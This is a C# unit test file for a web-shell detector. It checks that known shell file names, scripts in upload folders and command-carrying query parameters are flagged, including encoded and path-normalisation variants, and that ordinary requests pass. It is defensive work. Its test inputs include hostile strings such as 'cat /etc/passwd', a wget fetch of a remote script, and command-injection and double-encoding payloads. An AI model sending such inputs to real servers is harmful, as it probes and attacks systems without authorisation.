using Runova.ServerCore.Traffic;

namespace Runova.ServerCore.Tests.Traffic;

/// <summary>
/// T030 (E127): the web shell signals. A known shell's file name with a script extension, a script
/// under an upload folder, or a command parameter whose value looks like a shell command, in every
/// spelling nginx or the app would serve the same way.
/// </summary>
public sealed class ShellSignalsTests
{
    public static TheoryData<string> ShellNames()
    {
        var data = new TheoryData<string>();
        foreach (var name in ShellSignals.ShellNames)
        {
            data.Add($"/{name}.php");
        }

        return data;
    }

    public static TheoryData<string, string> UploadScripts()
    {
        var data = new TheoryData<string, string>();
        foreach (var folder in ShellSignals.UploadFolders)
        {
            foreach (var extension in ShellSignals.ScriptExtensions)
            {
                data.Add(folder, extension);
            }
        }

        return data;
    }

    public static TheoryData<string> CommandParameters()
    {
        var data = new TheoryData<string>();
        foreach (var name in ShellSignals.CommandParameters)
        {
            data.Add(name);
        }

        return data;
    }

    [Theory]
    [MemberData(nameof(ShellNames))]
    public void A_known_shell_name_with_a_script_extension_is_a_shell(string path)
    {
        Assert.Equal(ShellSignal.Name, ShellSignals.Of(path, null));
    }

    [Theory]
    [InlineData("/c99.php")]
    [InlineData("/wp-content/plugins/x/wso.php")]
    [InlineData("/r57.phtml")]
    [InlineData("/cmd.jsp")]
    [InlineData("/shell.aspx")]
    [InlineData("/b374k.php/run")]
    public void A_shell_name_anywhere_with_any_script_extension_is_a_shell(string path)
    {
        Assert.Equal(ShellSignal.Name, ShellSignals.Of(path, null));
    }

    [Theory]
    [MemberData(nameof(UploadScripts))]
    public void A_script_under_an_upload_folder_is_a_shell(string folder, string extension)
    {
        Assert.Equal(ShellSignal.UploadScript, ShellSignals.Of($"{folder}2026/12/report.{extension}", null));
        Assert.Equal(ShellSignal.UploadScript, ShellSignals.Of($"{folder}report.{extension}/more", null));
    }

    [Theory]
    [InlineData("/blog/wp-content/uploads/x.php")]
    [InlineData("/site/wp-content/uploads/2026/x.phar")]
    public void WordPress_uploads_in_a_sub_folder_count_too(string path)
    {
        Assert.Equal(ShellSignal.UploadScript, ShellSignals.Of(path, null));
    }

    [Theory]
    [MemberData(nameof(CommandParameters))]
    public void A_command_parameter_that_runs_a_command_is_a_shell(string name)
    {
        Assert.Equal(ShellSignal.Command, ShellSignals.Of("/index.php", $"{name}=id"));
        Assert.Equal(ShellSignal.Command, ShellSignals.Of("/", $"page=2&{name}=cat+/etc/passwd"));
        Assert.Equal(ShellSignal.Command, ShellSignals.Of("/", $"{name}=uname%20-a"));
        Assert.Equal(ShellSignal.Command, ShellSignals.Of("/", $"{name}=x;id"));
    }

    /// <summary>nginx decodes, merges slashes and resolves dot segments before it serves; double encoding gets through apps that decode again.</summary>
    [Theory]
    [InlineData("/wp-content/uploads/x%2Ephp", "UploadScript")]
    [InlineData("/wp-content/uploads/x%252Ephp", "UploadScript")]
    [InlineData("/%2575ploads/x.php", "UploadScript")]
    [InlineData("/WP-Content/Uploads/X.PHP", "UploadScript")]
    [InlineData("//wp-content//uploads//x.php", "UploadScript")]
    [InlineData("/./wp-content/./uploads/x.php", "UploadScript")]
    [InlineData("/blog/../uploads/x.php", "UploadScript")]
    [InlineData("/uploads/%2E%2E/uploads/x.php", "UploadScript")]
    [InlineData("/c%399.php", "Name")]
    [InlineData("/%2577so.php", "Name")]
    [InlineData("/C99.PHP", "Name")]
    [InlineData("//wso.php", "Name")]
    [InlineData("/x/../r57.php", "Name")]
    [InlineData("/./alfa.php", "Name")]
    public void Other_spellings_of_a_shell_path_count(string path, string expected)
    {
        Assert.Equal(Enum.Parse<ShellSignal>(expected), ShellSignals.Of(path, null));
    }

    [Theory]
    [InlineData("cmd=%69%64")]
    [InlineData("cmd=%2569d")]
    [InlineData("CMD=Whoami")]
    [InlineData("Cmd=LS+-la")]
    [InlineData("c=%2Fbin%2Fls+-la")]
    [InlineData("exec=cat%20/etc/passwd")]
    [InlineData("command=wget%20http://198.51.100.7/x.sh")]
    [InlineData("execute=echo%20%24(id)")]
    [InlineData("shell=x%7Cwhoami")]
    [InlineData("c=%60id%60")]
    [InlineData("cmd=id%26%26uname")]
    public void Other_spellings_of_a_command_parameter_count(string query)
    {
        Assert.Equal(ShellSignal.Command, ShellSignals.Of("/", query));
    }

    [Theory]
    [InlineData("/uploads/photo.jpg", null)]
    [InlineData("/wp-content/uploads/2026/12/report.pdf", null)]
    [InlineData("/images/logo.svg", null)]
    [InlineData("/files/archive.php.jpg", null)]
    [InlineData("/uploads", null)]
    [InlineData("/scripts/upload.php", null)]
    [InlineData("/index.php", null)]
    [InlineData("/blog/shell-companies", null)]
    [InlineData("/products/shell.html", null)]
    [InlineData("/c=1", null)]
    [InlineData("/", "c=1")]
    [InlineData("/search", "c=1&q=shell")]
    [InlineData("/", "command=refresh")]
    [InlineData("/", "cmd=")]
    [InlineData("/", "c=cat")]
    [InlineData("/", "exec=fast")]
    [InlineData("/", "cmd")]
    [InlineData("/", "q=cat+/etc/passwd")]
    public void Ordinary_requests_are_not_shells(string path, string? query)
    {
        Assert.Equal(ShellSignal.None, ShellSignals.Of(path, query));
    }

    [Fact]
    public void The_nginx_pattern_names_every_folder_and_extension()
    {
        var pattern = ShellSignals.UploadScriptsLocation;

        Assert.StartsWith("^/(?:", pattern, StringComparison.Ordinal);
        Assert.All(ShellSignals.UploadFolders, folder => Assert.Contains(folder.Trim('/'), pattern, StringComparison.Ordinal));
        Assert.All(ShellSignals.ScriptExtensions, extension => Assert.Contains(extension, pattern, StringComparison.Ordinal));
        Assert.EndsWith("(?:/|$)", pattern, StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("/wp-content/uploads/x.php", true)]
    [InlineData("/blog/wp-content/uploads/x.php", true)]
    [InlineData("/uploads/a/b.phtml", true)]
    [InlineData("/uploads/x.php/info", true)]
    [InlineData("/files/run.PY", true)]
    [InlineData("/uploads/photo.jpg", false)]
    [InlineData("/uploads/report.pdf", false)]
    [InlineData("/uploads/x.php.jpg", false)]
    [InlineData("/index.php", false)]
    [InlineData("/app/uploads/x.php", false)]
    public void The_nginx_pattern_matches_like_the_detector(string path, bool matches)
    {
        var regex = new System.Text.RegularExpressions.Regex(ShellSignals.UploadScriptsLocation, System.Text.RegularExpressions.RegexOptions.IgnoreCase);

        Assert.Equal(matches, regex.IsMatch(path));
    }
}
